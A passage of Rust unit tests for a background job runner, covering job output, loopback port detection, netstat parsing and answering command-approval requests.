        // Returns as soon as the line shows; the long limit only spares a slow machine.
        let out = output(id, 20, Some("Local:"), Duration::from_secs(60)).unwrap();
        assert!(
            out.contains("running") && out.contains("shows `Local:`"),
            "{out}"
        );
        assert!(out.contains("http://localhost:5173"), "{out}");
        assert!(list_jobs().contains(&format!("job {id}:")));
        let stopped = stop(id).unwrap();
        assert!(stopped.contains("was stopped"), "{stopped}");
        assert!(output(999_999, 5, None, Duration::ZERO).is_err());
    }

    #[test]
    fn the_port_a_background_run_listens_on_is_found() {
        let t = project();
        let port = 18093;
        let (exe, args) = if cfg!(windows) {
            (
                "powershell.exe",
                s(&[
                    "-NoProfile",
                    "-Command",
                    "$l = [System.Net.Sockets.TcpListener]::new([Net.IPAddress]::Loopback, 18093); $l.Start(); Start-Sleep 60",
                ]),
            )
        } else {
            (
                "python3",
                s(&["-m", "http.server", "18093", "--bind", "127.0.0.1"]),
            )
        };
        let mut server = program("listener", false);
        server.path = PathBuf::from(exe);
        let p = prepare(&[server], t.path(), "listener", &args, None).unwrap();
        let id = start(&p, t.path()).unwrap();
        let start_at = Instant::now();
        while !port_open_by_job(port) && start_at.elapsed() < Duration::from_secs(30) {
            std::thread::sleep(Duration::from_millis(500));
        }
        let found = job_ports();
        stop(id).unwrap();
        assert!(found.contains(&(id, port)), "{found:?}");
        assert!(list_jobs().contains("was stopped"));
    }

    #[test]
    fn netstat_lines_are_read() {
        let text = "  Proto  Local Address  Foreign Address  State  PID\n  TCP    127.0.0.1:5173   0.0.0.0:0   LISTENING   4242\n  TCP    [::1]:18082   [::]:0   LISTENING   77\n  TCP    127.0.0.1:5000   127.0.0.1:6000   ESTABLISHED   1\n  UDP    0.0.0.0:53   *:*   9";
        assert_eq!(parse_netstat(text), [(5173, 4242), (18082, 77)]);
    }

    #[test]
    fn approvals_are_answered_from_the_window() {
        let t = project();
        let p = prepare(
            &[program("yarn", true)],
            t.path(),
            "yarn",
            &s(&["test"]),
            None,
        )
        .unwrap();
        set_watcher(|| {});
        let path = t.path().to_path_buf();
        let asker = std::thread::spawn(move || ask(&path, &p, Duration::from_secs(10)));
        let id = loop {
            if let Some(r) = pending().into_iter().find(|r| r.run.command == "yarn test") {
                break r.id;
            }
            std::thread::sleep(Duration::from_millis(20));
        };
        answer(id, Answer::Always);
        assert_eq!(asker.join().unwrap(), Some(Answer::Always));
        assert!(!pending().iter().any(|r| r.id == id));
    }
}
